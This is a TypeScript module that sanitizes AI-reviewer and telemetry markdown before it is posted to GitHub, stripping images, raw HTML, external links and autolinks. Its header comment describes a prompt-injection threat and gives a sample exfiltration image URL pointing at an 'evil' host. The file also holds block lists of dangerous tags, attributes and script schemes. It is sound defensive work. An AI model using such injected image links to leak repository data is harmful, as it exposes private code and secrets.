/**
 * Sanitizes model-authored and telemetry-derived markdown before it is posted to GitHub.
 *
 * A pull request reviewer on a private repository can read both private source and attacker-writable
 * telemetry (ingested via public browser keys). Without sanitization, a prompt injection could
 * embed `![](https://evil/?d=secret)` or `<img src=...>` (zero-click exfiltration via GitHub's Camo
 * proxy) or external links. This module strips all images, raw HTML media/link/active tags and
 * tags with URL/active attributes, non-allowlisted link reference definitions, and external links
 * and autolinks, while preserving closed, unindented fenced code blocks outside HTML blocks (including
 * ```` ```suggestion ````) and links to the same repository or Maple's own domains. Inline code spans
 * are sanitized like prose, since GitHub does not always parse them as code.
 */
import { Number as Num, Array as Arr, Option, Schema, String as Str } from "effect"
import { decodeHTMLAttribute } from "entities"
import { decodeString } from "micromark-util-decode-string"

export interface SanitizePrMarkdownOptions {
	/** Repository web URL (e.g. `https://github.com/acme/web`); links under this repo stay clickable. */
	readonly repositoryUrl?: string | undefined
}

interface RepoAllowlist {
	readonly origin: string
	/** Lowercased `/owner/repo` without trailing slash. */
	readonly path: string
}

type Allowlist = Option.Option<RepoAllowlist>

const LINK_REMOVED = "(link removed)"
const CONTENT_REMOVED = "(content removed)"
const MAX_PASSES = 8

const decodeUrl = Schema.decodeUnknownOption(Schema.URLFromString)

const isPlainHttps = (url: URL): boolean =>
	url.protocol === "https:" && url.username === "" && url.password === ""

const parseAllowlist = (repositoryUrl: string | undefined): Allowlist =>
	Option.fromNullishOr(repositoryUrl).pipe(
		Option.flatMap((raw) => decodeUrl(Str.trim(raw))),
		Option.filter(isPlainHttps),
		Option.map((url) => ({
			origin: Str.toLowerCase(url.origin),
			path: Str.toLowerCase(Str.replace(/\/+$/, "")(url.pathname)),
		})),
		// Require at least `/owner/repo` so a bare host like `https://github.com` never allowlists all of GitHub.
		Option.filter((repo) => Arr.filter(Str.split("/")(repo.path), Str.isNonEmpty).length >= 2),
	)

const isMapleHost = (url: URL): boolean => {
	const host = Str.toLowerCase(url.hostname)
	return (host === "maple.dev" || Str.endsWith(".maple.dev")(host)) && url.port === ""
}

const isSameRepo = (url: URL, allowlist: Allowlist): boolean =>
	Option.exists(allowlist, ({ origin, path }) => {
		const urlPath = Str.toLowerCase(url.pathname)
		return (
			Str.toLowerCase(url.origin) === origin &&
			(urlPath === path || Str.startsWith(`${path}/`)(urlPath))
		)
	})

const UNSAFE_URL_CHAR = /[\s\\\p{Cc}]/u
// Dot-segments or encoded separators in the raw path could escape the repository prefix once parsed.
const PATH_ESCAPE = /(?:^|\/)\.\.(?:\/|$)|%2e%2e|%2f|%5c/i

/**
 * The URL to emit when `raw` is allowlisted. Escapes and character references are decoded the way
 * GitHub decodes a link destination; a decoded URL is emitted in canonical form to avoid parser differentials.
 */
const resolveAllowedUrl = (raw: string, allowlist: Allowlist): string | undefined => {
	const trimmed = Str.trim(raw)
	const decoded = Str.trim(decodeString(trimmed))
	return decodeUrl(decoded).pipe(
		Option.filter((url) => !UNSAFE_URL_CHAR.test(decoded) && isPlainHttps(url)),
		Option.filter(() => !PATH_ESCAPE.test(Str.replace(/[?#].*$/s, "")(decoded))),
		Option.filter((url) => isMapleHost(url) || isSameRepo(url, allowlist)),
		Option.map((url) => (decoded === trimmed ? trimmed : url.href)),
		Option.getOrUndefined,
	)
}

/** Serializes a validated URL as a bare GFM destination: spaces, parens and angle brackets are encoded. */
const serializeDest = (url: string): string =>
	Str.replace(
		/>/g,
		"%3E",
	)(
		Str.replace(
			/</g,
			"%3C",
		)(Str.replace(/\)/g, "%29")(Str.replace(/\(/g, "%28")(Str.replace(/ /g, "%20")(url)))),
	)

/** An angle-bracket destination may hold literal spaces, which GitHub encodes; encode them before checks. */
const encodeAngleSpaces = Str.replace(/ /g, "%20")

const normalizeLabel = (label: string): string => Str.toLowerCase(Str.replace(/\s+/g, " ")(Str.trim(label)))

interface Segment {
	readonly kind: "fence" | "text"
	readonly text: string
}

const OPEN_FENCE = /^ {0,3}(`{3,}|~{3,})(.*)$/
const CLOSE_FENCE = /^ {0,3}(`{3,}|~{3,})[ \t]*$/
/** A line that could open an HTML block (also inside quotes or list items), which can swallow later fences. */
const HTML_BLOCK_START = /^[ \t]*(?:>[ \t]*)*(?:(?:[-+*]|\d{1,9}[.)])[ \t]+)*</
/** HTML blocks that run past blank lines (comments, CDATA, `<pre>`, ...): no later fence is trusted. */
const HTML_RAW_BLOCK_START =
	/^[ \t]*(?:>[ \t]*)*(?:(?:[-+*]|\d{1,9}[.)])[ \t]+)*<(?:[!?]|(?:script|pre|style|textarea)(?:[\s>]|$))/i

/**
 * Splits markdown into closed fenced code blocks (kept verbatim) and non-fence text segments.
 * An unclosed fence is NOT trusted as protected text (its contents are still sanitized) and its
 * closing delimiter is returned so callers can close it and prevent fence-inversion attacks against
 * later code blocks in the same GitHub comment.
 */
const splitFences = (
	markdown: string,
): { readonly segments: ReadonlyArray<Segment>; readonly unclosedFence: string | undefined } => {
	const normalized = Str.replace(/\r\n?/g, "\n")(markdown)
	const lines = Str.split("\n")(normalized)
	const segments: Array<Segment> = []
	let textBuf: Array<string> = []
	let unclosedFence: string | undefined
	// Fences are only trusted where GitHub surely sees one: unindented, outside any HTML block.
	let htmlUntilBlank = false
	let htmlForever = false

	const flushText = () => {
		if (textBuf.length > 0) {
			segments.push({ kind: "text", text: Arr.join(textBuf, "\n") })
			textBuf = []
		}
	}

	let i = 0
	while (i < lines.length) {
		const line = lines[i] ?? ""
		const open = OPEN_FENCE.exec(line)
		const marker = open?.[1]
		const info = open?.[2] ?? ""
		const isBacktick = marker !== undefined && Str.startsWith("`")(marker)
		// CommonMark §4.5: backtick fence info strings may not contain backticks.
		if (marker !== undefined && (!isBacktick || !Str.includes("`")(info))) {
			const fenceChar = isBacktick ? "`" : "~"
			let closeIdx = -1
			for (let j = Num.increment(i); j < lines.length; j = Num.increment(j)) {
				const close = CLOSE_FENCE.exec(lines[j] ?? "")
				const closeMarker = close?.[1]
				if (
					closeMarker !== undefined &&
					Str.startsWith(fenceChar)(closeMarker) &&
					closeMarker.length >= marker.length
				) {
					closeIdx = j
					break
				}
			}
			if (closeIdx !== -1 && (htmlUntilBlank || htmlForever || !/^[`~]/.test(line))) {
				// GitHub may read these lines as HTML or list item content, so they are sanitized instead.
				textBuf.push(...lines.slice(i, Num.increment(closeIdx)))
				i = Num.increment(closeIdx)
				continue
			}
			if (closeIdx !== -1) {
				flushText()
				segments.push({
					kind: "fence",
					text: Arr.join(lines.slice(i, Num.increment(closeIdx)), "\n"),
				})
				i = Num.increment(closeIdx)
				continue
			}
			// Unclosed fence: flush preceding paragraph lines first so inline code spans cannot
			// pair across a block-interrupting fence opener, then sanitize the fence lines too.
			flushText()
			unclosedFence = marker
			segments.push({ kind: "text", text: Arr.join(lines.slice(i), "\n") })
			break
		}
		if (Str.trim(line) === "") htmlUntilBlank = false
		else if (HTML_RAW_BLOCK_START.test(line)) htmlForever = true
		else if (HTML_BLOCK_START.test(line)) htmlUntilBlank = true
		textBuf.push(line)
		i = Num.increment(i)
	}
	flushText()
	return { segments, unclosedFence }
}

// Any indentation: inside list items (`10. `, nested lists) GitHub still reads a 4+ space line as a definition.
const REF_DEF_PREFIX =
	/^(?:[ \t]*(?:>|(?:[-+*]|\d{1,9}[.)])(?=[ \t])))*[ \t]*\[((?:\\[^\n]|[^\\\]\n])+)\]:[ \t]*(.*)$/

// A label left open at the end of a line, possibly continued on later lines of the same paragraph.
// Label alternatives are disjoint (a backslash always starts an escape), so matching stays linear.
const REF_LABEL_OPEN = /^(?:[ \t]*(?:>|(?:[-+*]|\d{1,9}[.)])(?=[ \t])))*[ \t]*\[((?:\\[^\n]|[^\\\]\n])*\\?)$/
// GitHub's cmark caps labels at 999 characters; a little slack only drops more, and bounds the lookahead.
const MAX_REF_LABEL_LENGTH = 1100

/**
 * Scans a label continuation line: the index of its closing `]:`, "more" when the label goes on,
 * or "bad" on an unescaped bracket that cannot belong to a label (CommonMark forbids them).
 */
const scanLabelLine = (line: string): number | "more" | "bad" => {
	let pos = 0
	while (pos < line.length) {
		const ch = line[pos]
		if (ch === "\\") pos = Num.sum(pos, 2)
		else if (ch === "[") return "bad"
		else if (ch === "]") return line[Num.increment(pos)] === ":" ? pos : "bad"
		else pos = Num.increment(pos)
	}
	return "more"
}

/** A definition starting at line `start`: its label, the text after `]:`, and the line holding `]:`. */
const findRefDefinition = (
	lines: ReadonlyArray<string>,
	start: number,
): { readonly label: string; readonly rest: string; readonly end: number } | undefined => {
	const line = lines[start] ?? ""
	const single = REF_DEF_PREFIX.exec(line)
	if (single !== null) return { label: single[1] ?? "", rest: single[2] ?? "", end: start }
	const open = REF_LABEL_OPEN.exec(line)
	if (open === null) return undefined
	const parts = [open[1] ?? ""]
	let length = parts[0]?.length ?? 0
	let j = Num.increment(start)
	while (j < lines.length && length <= MAX_REF_LABEL_LENGTH) {
		const stripped = Str.trim(Str.replace(/^(?:[ \t]*>)*/, "")(lines[j] ?? ""))
		if (stripped === "") return undefined
		const close = scanLabelLine(stripped)
		if (close === "bad") return undefined
		if (close !== "more") {
			parts.push(Str.slice(0, close)(stripped))
			return {
				label: Arr.join(parts, "\n"),
				rest: Str.trimStart(Str.slice(Num.sum(close, 2))(stripped)),
				end: j,
			}
		}
		parts.push(stripped)
		length = Num.sum(length, Num.increment(stripped.length))
		j = Num.increment(j)
	}
	return undefined
}

const extractRefDestination = (rest: string): string | undefined => {
	const trimmed = Str.trim(rest)
	if (trimmed === "") return undefined
	if (Str.startsWith("<")(trimmed)) {
		const end = Str.indexOf(">", 1)(trimmed)
		return Option.isNone(end) ? undefined : encodeAngleSpaces(Str.slice(1, end.value)(trimmed))
	}
	const match = /^[^\s]+/.exec(trimmed)
	return match?.[0]
}

/** End of a `<...>` destination after its first unescaped `>`, or -1 when it never closes. */
const angleDestEnd = (text: string): number => {
	let pos = 1
	while (pos < text.length) {
		const ch = text[pos]
		if (ch === "\\") pos = Num.sum(pos, 2)
		else if (ch === ">") return Num.increment(pos)
		else if (ch === "<" || ch === "\n") return -1
		else pos = Num.increment(pos)
	}
	return -1
}

/** Whether a destination can complete a definition: only a title or nothing may follow it. */
const continuesRefDefinition = (line: string): boolean => {
	const trimmed = Str.trimStart(line)
	const destEnd = Str.startsWith("<")(trimmed)
		? angleDestEnd(trimmed)
		: (/^[^\s]+/.exec(trimmed)?.[0].length ?? 0)
	return destEnd > 0 && /^(?:\s*$|\s+["'(])/.test(Str.slice(destEnd)(trimmed))
}

/**
 * Strips link reference definitions (`[label]: url`) whose destination is not allowlisted,
 * including definitions nested in blockquotes/lists or with the destination on the next line.
 */
const filterRefDefinitions = (text: string, allowlist: Allowlist, definedLabels: Set<string>): string => {
	const lines = Str.split("\n")(text)
	const kept: Array<string> = []
	let i = 0
	while (i < lines.length) {
		const line = lines[i] ?? ""
		const def = findRefDefinition(lines, i)
		if (def !== undefined) {
			const { label, rest, end } = def
			if (Str.trim(label) !== "") {
				const sameLineDest = extractRefDestination(rest)
				// Prose after the destination makes it a paragraph on GitHub, sanitized like other text.
				if (sameLineDest !== undefined && !continuesRefDefinition(rest)) {
					kept.push(...lines.slice(i, Num.increment(end)))
					i = Num.increment(end)
					continue
				}
				if (sameLineDest !== undefined) {
					const allowed = resolveAllowedUrl(sameLineDest, allowlist)
					if (allowed !== undefined) {
						definedLabels.add(normalizeLabel(label))
						// Emit clean `[label]: url` without unvalidated titles or entities.
						kept.push(`[${label}]: ${serializeDest(allowed)}`)
					}
					i = Num.increment(end)
					continue
				}
				// Destination may sit on the following line in CommonMark §4.7.
				const nextLine = lines[Num.increment(end)]
				if (nextLine !== undefined) {
					const strippedNext = Str.replace(/^(?:[ \t]*>[ \t]?)*/, "")(nextLine)
					const nextDest = extractRefDestination(strippedNext)
					if (nextDest !== undefined && continuesRefDefinition(strippedNext)) {
						const allowed = resolveAllowedUrl(nextDest, allowlist)
						if (allowed !== undefined) {
							definedLabels.add(normalizeLabel(label))
							kept.push(`[${label}]: ${serializeDest(allowed)}`)
						}
						i = Num.sum(end, 2)
						continue
					}
				}
				// Bare `[label]:` with no valid destination: drop to avoid broken reference tricks.
				i = Num.increment(end)
				continue
			}
		}
		kept.push(line)
		i = Num.increment(i)
	}
	return Arr.join(kept, "\n")
}

const LINE_FENCE_PREFIX = /^ {0,3}(?:`{3,}|~{3,})/

/** Finds the closing backtick run of exact length `ticks` without crossing a blank line or fence opener. */
const findInlineCodeClose = (text: string, start: number, ticks: number): number => {
	let pos = start
	while (pos < text.length) {
		const ch = text[pos]
		if (ch === "\n") {
			let next = Num.increment(pos)
			while (next < text.length && (text[next] === " " || text[next] === "\t"))
				next = Num.increment(next)
			if (text[next] === "\n") return -1
			if (LINE_FENCE_PREFIX.test(Str.slice(Num.increment(pos))(text))) return -1
			pos = Num.increment(pos)
			continue
		}
		if (ch === "`") {
			let run = 0
			while (Num.sum(pos, run) < text.length && text[Num.sum(pos, run)] === "`")
				run = Num.increment(run)
			if (run === ticks) return pos
			pos = Num.sum(pos, run)
			continue
		}
		pos = Num.increment(pos)
	}
	return -1
}

const isBlankLineAt = (text: string, pos: number): boolean => {
	if (text[pos] !== "\n") return false
	let next = Num.increment(pos)
	while (next < text.length && (text[next] === " " || text[next] === "\t")) next = Num.increment(next)
	return text[next] === "\n"
}

/**
 * Parses a balanced `[...]` label starting at `openIndex`, respecting escapes and inline code spans.
 * `memo` records the outcome for every opener the scan passes, so unmatched openers stay linear.
 */
const parseBracketed = (
	text: string,
	openIndex: number,
	memo: Map<number, number>,
): { readonly content: string; readonly closeIndex: number } | undefined => {
	const cached = memo.get(openIndex)
	if (cached !== undefined) {
		return cached === -1
			? undefined
			: { content: Str.slice(Num.increment(openIndex), cached)(text), closeIndex: cached }
	}
	const open: Array<number> = [openIndex]
	const fail = () => {
		Arr.forEach(open, (index) => memo.set(index, -1))
		return undefined
	}
	let pos = Num.increment(openIndex)
	while (pos < text.length) {
		const ch = text[pos]
		if (isBlankLineAt(text, pos)) return fail()
		if (ch === "\\" && Num.increment(pos) < text.length) {
			pos = Num.sum(pos, 2)
			continue
		}
		if (ch === "`") {
			let ticks = 0
			while (Num.sum(pos, ticks) < text.length && text[Num.sum(pos, ticks)] === "`")
				ticks = Num.increment(ticks)
			const close = findInlineCodeClose(text, Num.sum(pos, ticks), ticks)
			pos = close === -1 ? Num.sum(pos, ticks) : Num.sum(close, ticks)
			continue
		}
		if (ch === "[") {
			open.push(pos)
			pos = Num.increment(pos)
			continue
		}
		if (ch === "]") {
			const opener = open.pop()
			if (opener !== undefined) memo.set(opener, pos)
			if (open.length === 0) {
				return { content: Str.slice(Num.increment(openIndex), pos)(text), closeIndex: pos }
			}
			pos = Num.increment(pos)
			continue
		}
		pos = Num.increment(pos)
	}
	return fail()
}

const skipInlineWs = (text: string, start: number): number | undefined => {
	let pos = start
	let sawNewline = false
	while (pos < text.length) {
		const ch = text[pos]
		if (ch === " " || ch === "\t") {
			pos = Num.increment(pos)
			continue
		}
		if (ch === "\n") {
			if (sawNewline) return undefined
			sawNewline = true
			pos = Num.increment(pos)
			continue
		}
		break
	}
	return pos
}

// GitHub's cmark rejects a destination nested deeper than this, which also keeps unclosed `[a](x` runs linear.
const MAX_DEST_PAREN_DEPTH = 32

/** Parses CommonMark `(dest "title")` starting at `openParen`, supporting `<url>` and balanced parens. */
const parseLinkDestination = (
	text: string,
	openParen: number,
): { readonly rawDest: string; readonly closeIndex: number } | undefined => {
	const afterOpen = skipInlineWs(text, Num.increment(openParen))
	if (afterOpen === undefined) return undefined
	let pos = afterOpen
	if (text[pos] === ")") return { rawDest: "", closeIndex: pos }

	let rawDest = ""
	if (text[pos] === "<") {
		pos = Num.increment(pos)
		const destStart = pos
		let closed = false
		while (pos < text.length) {
			const ch = text[pos]
			if (ch === "\n" || ch === "\r" || ch === "<") return undefined
			if (ch === "\\" && Num.increment(pos) < text.length && text[Num.increment(pos)] !== "\n") {
				pos = Num.sum(pos, 2)
				continue
			}
			if (ch === ">") {
				rawDest = encodeAngleSpaces(Str.slice(destStart, pos)(text))
				pos = Num.increment(pos)
				closed = true
				break
			}
			pos = Num.increment(pos)
		}
		if (!closed) return undefined
	} else {
		const destStart = pos
		let parenDepth = 0
		while (pos < text.length) {
			const ch = text[pos]
			if (ch === undefined) break
			if (ch === "\\" && Num.increment(pos) < text.length && text[Num.increment(pos)] !== "\n") {
				pos = Num.sum(pos, 2)
				continue
			}
			const code = Option.getOrElse(Str.charCodeAt(0)(ch), () => 0)
			if (code <= 0x20 || code === 0x7f) break
			if (ch === "(") {
				parenDepth = Num.increment(parenDepth)
				if (parenDepth > MAX_DEST_PAREN_DEPTH) return undefined
				pos = Num.increment(pos)
				continue
			}
			if (ch === ")") {
				if (parenDepth === 0) break
				parenDepth = Num.decrement(parenDepth)
				pos = Num.increment(pos)
				continue
			}
			pos = Num.increment(pos)
		}
		rawDest = Str.slice(destStart, pos)(text)
	}

	const afterDest = skipInlineWs(text, pos)
	if (afterDest === undefined) return undefined
	if (text[afterDest] === ")") return { rawDest, closeIndex: afterDest }

	// Optional title (`"..."`, `'...'`, or `(...)`), separated by whitespace from the destination.
	if (afterDest === pos) return undefined
	const quote = text[afterDest]
	if (quote !== '"' && quote !== "'" && quote !== "(") return undefined
	const closeQuote = quote === "(" ? ")" : quote
	pos = Num.increment(afterDest)
	let titleClosed = false
	while (pos < text.length) {
		const ch = text[pos]
		if (isBlankLineAt(text, pos)) return undefined
		if (ch === "\\" && Num.increment(pos) < text.length) {
			pos = Num.sum(pos, 2)
			continue
		}
		if (quote === "(" && ch === "(") return undefined
		if (ch === closeQuote) {
			pos = Num.increment(pos)
			titleClosed = true
			break
		}
		pos = Num.increment(pos)
	}
	if (!titleClosed) return undefined
	const afterTitle = skipInlineWs(text, pos)
	if (afterTitle === undefined || text[afterTitle] !== ")") return undefined
	return { rawDest, closeIndex: afterTitle }
}

const AUTOLINK_SCHEMES: ReadonlySet<string> = new Set([
	"blob",
	"data",
	"file",
	"ftp",
	"ftps",
	"git",
	"http",
	"https",
	"irc",
	"ircs",
	"javascript",
	"mailto",
	"ssh",
	"tel",
	"vbscript",
	"xmpp",
])

/** Tags that fetch external resources, embed active/media content, or create forms/scripts. */
const DANGEROUS_HTML_TAGS: ReadonlySet<string> = new Set([
	"applet",
	"area",
	"audio",
	"base",
	"bgsound",
	"embed",
	"form",
	"frame",
	"frameset",
	"iframe",
	"image",
	"img",
	"input",
	"link",
	"marquee",
	"math",
	"meta",
	"object",
	"picture",
	"plaintext",
	"portal",
	"pre",
	"script",
	"source",
	"style",
	"svg",
	"textarea",
	"title",
	"track",
	"video",
	"xmp",
])

/** Tags stripped even if bare after an identifier (never valid TypeScript generic type parameters). */
const ALWAYS_DANGEROUS_EVEN_BARE: ReadonlySet<string> = new Set([
	"audio",
	"embed",
	"iframe",
	"img",
	"object",
	"picture",
	"script",
	"style",
	"svg",
	"video",
])

const DANGEROUS_ATTR_PATTERN =
	/(?:^|[\s/])(?:action|background|cite|data|dynsrc|formaction|href|longdesc|lowsrc|on[a-z]+|ping|poster|src|srcset|style|usemap|xlink:href)\s*=/i

const DANGEROUS_URL_IN_ATTR_PATTERN = /(?:https?:\/\/|data:|javascript:|vbscript:|\/\/)/i

const AUTOLINK_PATTERN = /^<([a-zA-Z][a-zA-Z0-9+.-]{1,31}):([^\s<>]*)>/
const HTML_TAG_START_PATTERN = /^<(\/?)([a-zA-Z][a-zA-Z0-9:-]*)(?=[\s/>]|$)/
const BARE_URL_PATTERN = /^(?:https?:\/\/|www\.)[^\s<>]+/i

/** Finds where an HTML tag ends (at unquoted `>`, or on an unclosed tag at next `<`, blank line, or EOF). */
const scanHtmlTagEnd = (
	text: string,
	start: number,
): { readonly contentEnd: number; readonly tagEnd: number; readonly closed: boolean } => {
	let pos = start
	let quote: "'" | '"' | undefined
	while (pos < text.length) {
		const ch = text[pos]
		if (quote !== undefined) {
			if (ch === quote) quote = undefined
			else if (isBlankLineAt(text, pos)) {
				return { contentEnd: pos, tagEnd: pos, closed: false }
			}
			pos = Num.increment(pos)
			continue
		}
		if (ch === '"' || ch === "'") {
			quote = ch
			pos = Num.increment(pos)
			continue
		}
		if (ch === ">") {
			return { contentEnd: pos, tagEnd: Num.increment(pos), closed: true }
		}
		if (ch === "<" || isBlankLineAt(text, pos)) {
			return { contentEnd: pos, tagEnd: pos, closed: false }
		}
		pos = Num.increment(pos)
	}
	return { contentEnd: pos, tagEnd: pos, closed: false }
}

/** Trims trailing GFM punctuation and unbalanced closing parens/brackets from a bare URL match. */
const trimBareUrl = (raw: string): string => {
	// Delimiter balances are counted once and updated as the suffix shrinks, keeping this linear.
	const count = (c: string) => Num.decrement(Str.split(c)(raw).length)
	let parens = Num.subtract(count(")"), count("("))
	let brackets = Num.subtract(count("]"), count("["))
	let end = raw.length
	while (end > 0) {
		const ch = raw[Num.decrement(end)]
		if (ch === undefined) break
		if (/[.,;:!?*"'~]/.test(ch)) {
			end = Num.decrement(end)
			continue
		}
		if ((ch === ")" && parens > 0) || (ch === "]" && brackets > 0)) {
			if (ch === ")") parens = Num.decrement(parens)
			else brackets = Num.decrement(brackets)
			end = Num.decrement(end)
			continue
		}
		break
	}
	return Str.slice(0, end)(raw)
}

/** Link labels nested deeper than this are dropped whole instead of recursed into (stack safety). */
const MAX_LABEL_DEPTH = 32

const sanitizeInlinePass = (
	text: string,
	allowlist: Allowlist,
	definedLabels: ReadonlySet<string>,
	depth = 0,
): string => {
	let out = ""
	let i = 0
	const brackets = new Map<number, number>()
	while (i < text.length) {
		const ch = text[i]

		// 1. Inline code spans: contents are sanitized too (unchanged when harmless), since a table pipe,
		// block start, HTML tag or comment can end a span GitHub never treats as code.
		if (ch === "`") {
			let ticks = 0
			while (Num.sum(i, ticks) < text.length && text[Num.sum(i, ticks)] === "`")
				ticks = Num.increment(ticks)
			const close = findInlineCodeClose(text, Num.sum(i, ticks), ticks)
			if (close !== -1) {
				const fence = Str.slice(i, Num.sum(i, ticks))(text)
				const content = Str.slice(Num.sum(i, ticks), close)(text)
				const clean = sanitizeInlinePass(content, allowlist, definedLabels, Num.increment(depth))
				// An emptied span is dropped: a bare run of backticks at a line start would open a fence.
				if (clean !== "" || content === "") out += `${fence}${clean}${fence}`
				i = Num.sum(close, ticks)
				continue
			}
			out = `${out}${Str.slice(i, Num.sum(i, ticks))(text)}`
			i = Num.sum(i, ticks)
			continue
		}

		// 2. Backslash escapes: preserve escaped character so `\![a](url)` is handled as `[a](url)`.
		if (ch === "\\" && Num.increment(i) < text.length) {
			out = `${out}${Str.slice(i, Num.sum(i, 2))(text)}`
			i = Num.sum(i, 2)
			continue
		}

		// 3. Markdown images: inline `![alt](dest)`, reference `![alt][ref]` / `![alt][]`, shortcut `![alt]`.
		if (ch === "!" && text[Num.increment(i)] === "[") {
			const label = parseBracketed(text, Num.increment(i), brackets)
			if (label !== undefined) {
				const afterLabel = Num.increment(label.closeIndex)
				if (text[afterLabel] === "(") {
					const dest = parseLinkDestination(text, afterLabel)
					if (dest !== undefined) {
						i = Num.increment(dest.closeIndex)
						continue
					}
				} else if (text[afterLabel] === "[") {
					const ref = parseBracketed(text, afterLabel, brackets)
					if (ref !== undefined) {
						i = Num.increment(ref.closeIndex)
						continue
					}
				} else if (definedLabels.size > 0) {
					// GitHub matches labels by Unicode case folding (`ẞ` = `SS`), so any kept definition counts.
					i = afterLabel
					continue
				}
			}
			out += "!"
			i = Num.increment(i)
			continue
		}

		// 4. Markdown links: `[label](dest)`.
		if (ch === "[") {
			const label = parseBracketed(text, i, brackets)
			if (label !== undefined && text[Num.increment(label.closeIndex)] === "(") {
				const dest = parseLinkDestination(text, Num.increment(label.closeIndex))
				if (dest !== undefined) {
					if (depth >= MAX_LABEL_DEPTH) {
						out = `${out}${LINK_REMOVED}`
						i = Num.increment(dest.closeIndex)
						continue
					}
					const cleanLabel = sanitizeInlinePass(
						label.content,
						allowlist,
						definedLabels,
						Num.increment(depth),
					)
					const allowed = resolveAllowedUrl(dest.rawDest, allowlist)
					if (allowed !== undefined) {
						// Drop links whose sole visible content was a stripped image (`[![img](evil)](safe)`).
						if (Str.trim(cleanLabel) !== "" || Str.trim(label.content) === "") {
							out += `[${cleanLabel}](${serializeDest(allowed)})`
						}
					} else {
						out = `${out}${cleanLabel}`
					}
					i = Num.increment(dest.closeIndex)
					continue
				}
			}
			out += "["
			i = Num.increment(i)
			continue
		}

		// 5. Angle-bracket autolinks (`<https://...>`) and raw HTML tags (`<img ...>`, `<a ...>`, etc.).
		if (ch === "<") {
			const tail = Str.slice(i)(text)
			const autolink = AUTOLINK_PATTERN.exec(tail)
			if (autolink !== null) {
				const scheme = Str.toLowerCase(autolink[1] ?? "")
				const rest = autolink[2] ?? ""
				if (AUTOLINK_SCHEMES.has(scheme) || Str.startsWith("//")(rest)) {
					const inner = `${autolink[1] ?? ""}:${rest}`
					const allowed = resolveAllowedUrl(inner, allowlist)
					out = `${out}${allowed !== undefined ? `<${allowed}>` : LINK_REMOVED}`
					i = Num.sum(i, autolink[0].length)
					continue
				}
			}

			// Comments, CDATA, declarations and processing instructions can hide or swallow later output.
			if (/^<[!?]/.test(tail)) {
				out += "&lt;"
				i = Num.increment(i)
				continue
			}

			const htmlStart = HTML_TAG_START_PATTERN.exec(tail)
			if (htmlStart !== null) {
				const isClosing = htmlStart[1] === "/"
				const tagName = Str.toLowerCase(htmlStart[2] ?? "")
				const afterName = Num.sum(
					Num.sum(Num.increment(i), isClosing ? 1 : 0),
					htmlStart[2]?.length ?? 0,
				)
				const scanned = scanHtmlTagEnd(text, afterName)
				const attrRegion = Str.slice(afterName, scanned.contentEnd)(text)
				const hasAttrs = /[^\s/]/.test(attrRegion)
				const precededByIdent = i > 0 && /[A-Za-z0-9_$]/.test(text[Num.decrement(i)] ?? "")

				let shouldStrip = false
				if (DANGEROUS_HTML_TAGS.has(tagName)) {
					const looksLikeTsGeneric =
						!isClosing &&
						!hasAttrs &&
						scanned.closed &&
						precededByIdent &&
						!ALWAYS_DANGEROUS_EVEN_BARE.has(tagName)
					shouldStrip = !looksLikeTsGeneric
				} else if (tagName === "a") {
					shouldStrip = isClosing || hasAttrs || !scanned.closed || !precededByIdent
				} else if (hasAttrs) {
					const decodedAttrs = decodeHTMLAttribute(attrRegion)
					shouldStrip =
						DANGEROUS_ATTR_PATTERN.test(attrRegion) ||
						DANGEROUS_ATTR_PATTERN.test(decodedAttrs) ||
						DANGEROUS_URL_IN_ATTR_PATTERN.test(decodedAttrs)
				}

				if (shouldStrip) {
					i = scanned.tagEnd
					continue
				}
			}

			out += "<"
			i = Num.increment(i)
			continue
		}

		// 6. GFM bare URL autolinks (`https://...`, `http://...`, `www....`).
		const prev = i > 0 ? text[Num.decrement(i)] : undefined
		const isW = ch === "w" || ch === "W"
		const isH = ch === "h" || ch === "H"
		const atUrlBoundary =
			prev === undefined || (isW ? !/[A-Za-z0-9_.]/.test(prev) : !/[A-Za-z0-9_]/.test(prev))
		if (atUrlBoundary && (isH || isW)) {
			const match = BARE_URL_PATTERN.exec(Str.slice(i)(text))
			if (match !== null) {
				const matched = trimBareUrl(match[0])
				if (matched.length > 0) {
					const candidate = Str.startsWith("www.")(Str.toLowerCase(matched))
						? `https://${matched}`
						: matched
					const allowed = resolveAllowedUrl(candidate, allowlist)
					// GitHub links a bare `www.` as http, so emit the https URL that passed the check.
					out = `${out}${allowed !== undefined ? candidate : LINK_REMOVED}`
					i = Num.sum(i, matched.length)
					continue
				}
			}
		}

		out = `${out}${ch ?? ""}`
		i = Num.increment(i)
	}
	return out
}

/**
 * Sanitizes markdown before posting to GitHub: strips all images, raw HTML media/link/active tags
 * and tags carrying URL/active attributes, non-allowlisted link reference definitions, and external
 * links/autolinks. Preserves closed fenced code blocks GitHub surely parses as code (including
 * `suggestion` blocks) and links to `options.repositoryUrl` or `maple.dev` / `*.maple.dev`.
 */
export const sanitizePrMarkdown = (markdown: string, options: SanitizePrMarkdownOptions = {}): string => {
	if (markdown === "") return markdown
	const allowlist = parseAllowlist(options.repositoryUrl)
	const { segments, unclosedFence } = splitFences(markdown)
	const definedLabels = new Set<string>()

	// First pass across all non-fence segments collects allowlisted reference definitions so shortcut
	// images (`![ref]`) referencing them can still be stripped anywhere in the document.
	const afterRefFilter = Arr.map(segments, (segment) =>
		segment.kind === "fence"
			? segment
			: { kind: "text" as const, text: filterRefDefinitions(segment.text, allowlist, definedLabels) },
	)

	const sanitized = Arr.map(afterRefFilter, (segment) => {
		if (segment.kind === "fence") return segment.text
		let current = segment.text
		for (let pass = 0; pass < MAX_PASSES; pass = Num.increment(pass)) {
			const next = sanitizeInlinePass(current, allowlist, definedLabels)
			if (next === current) return current
			current = next
		}
		// Still changing after the last pass: markup could reassemble on it, so none of it is emitted.
		return CONTENT_REMOVED
	})

	const joined = Arr.join(sanitized, "\n")
	return unclosedFence === undefined ? joined : `${joined}\n${unclosedFence}`
}

/**
 * Sanitizes a field rendered on one line (a title, list item or table cell). Newlines are folded
 * first, so nothing the sanitizer would keep as a fenced block can lose its fence afterwards.
 */
export const sanitizePrInline = (value: string, options: SanitizePrMarkdownOptions = {}): string =>
	Str.trim(
		Str.replace(/\s*\n\s*/g, " ")(sanitizePrMarkdown(Str.replace(/\s*[\r\n]\s*/g, " ")(value), options)),
	)
